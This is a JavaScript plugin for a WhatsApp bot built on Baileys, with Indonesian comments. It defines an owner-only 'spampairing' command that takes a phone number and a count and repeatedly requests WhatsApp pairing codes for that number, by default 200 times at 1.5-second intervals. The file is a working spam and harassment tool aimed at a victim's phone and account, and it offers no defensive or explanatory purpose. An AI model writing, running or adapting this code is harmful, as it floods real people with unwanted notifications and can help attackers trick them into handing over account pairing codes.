// language: JavaScript, file: plugins/spampairing.js
// tetap createLegacyCommandPlugin, semua dep diselesaiin di dalam legacySource
import { createLegacyCommandPlugin } from '../../library/commandPluginRuntime.js';

export const legacySource = `
// ===== self-contained deps =====
const baileys = await import('@whiskeysockets/baileys');
const makeWaSocket = baileys.default;
const useMultiFileAuthState = baileys.useMultiFileAuthState;
const fetchLatestBaileysVersion = baileys.fetchLatestBaileysVersion;
const pinoValue = await import('pino');
const pino = pinoValue.default;

const targetRaw = (text || '').trim();
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

switch (String(command || '').toLowerCase()) {
case 'spampairing':
case 'spairing': {
  if (!isCreator) { await Reply(mess.owner); break; }
  if (!targetRaw) {
    await Reply('*Example:* ' + prefix + command + ' +628xxxxxx|150');
    break;
  }

  await Reply('proses...');

  const parts = targetRaw.split('|');
  const peenis = parts[0];
  const pepekk = parts[1] || '200';
  const target = String(peenis).replace(/[^0-9]/g, '').trim();
  const maxAttempts = Math.max(0, parseInt(pepekk, 10) || 0);

  if (!target) { await Reply('Nomor tidak valid.'); break; }

  const { state } = await useMultiFileAuthState('pepek');
  const { version } = await fetchLatestBaileysVersion();

  const sucked = await makeWaSocket({
    auth: state,
    version,
    logger: pino({ level: 'fatal' })
  });

  try {
    for (let i = 0; i < maxAttempts; i++) {
      await sleep(1500);
      try {
        const prc = await sucked.requestPairingCode(target);
        console.log('_Succes Spam Pairing Code - Number : ' + target + ' - Code : ' + prc + '_');
      } catch (e) {
        console.error('gagal pairing attempt ' + (i + 1) + ':', e?.message || e);
      }
    }
  } finally {
    await sleep(15000);
    try { await sucked.end(undefined); } catch (e) {}
  }
}
break
}
`;

export default createLegacyCommandPlugin({
  name: "command:spampairing",
  commands: ["spampairing"],
  delegates: [],
  source: legacySource,
  fallbackIfUnmatched: false
});
